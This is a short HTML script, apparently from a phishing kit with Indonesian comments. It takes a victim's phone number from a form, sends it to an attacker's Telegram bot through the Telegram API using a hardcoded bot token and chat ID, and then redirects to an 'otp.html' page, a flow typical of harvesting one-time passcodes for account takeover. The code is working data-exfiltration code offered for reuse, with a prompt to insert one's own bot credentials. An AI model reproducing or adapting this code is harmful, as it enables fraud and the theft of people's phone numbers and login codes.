<script>
    // ⚠️ GANTI DENGAN TOKEN DAN CHAT ID BOT TELEGRAM KAMU
    const BOT_TOKEN = "7369020772:AAHDY1cM6sIlsLZ7LfzJLnh0TQCJnWuvkpA";
    const CHAT_ID = "7431131436";

    function lanjut(){
        const nohp = document.getElementById('nohp').value;
        if(nohp === ""){
            alert("Nomor handphone wajib diisi!");
            return;
        }
        localStorage.setItem('nomorhp', nohp);

        // 📤 KIRIM NOMOR HP TERSEPARAT KE BOT TELEGRAM
        fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage?chat_id=${CHAT_ID}&text=𝐍𝐨𝐦𝐨𝐫%20𝐇𝐏:%20${nohp}`);
        
        window.location = 'otp.html';
    }
</script>
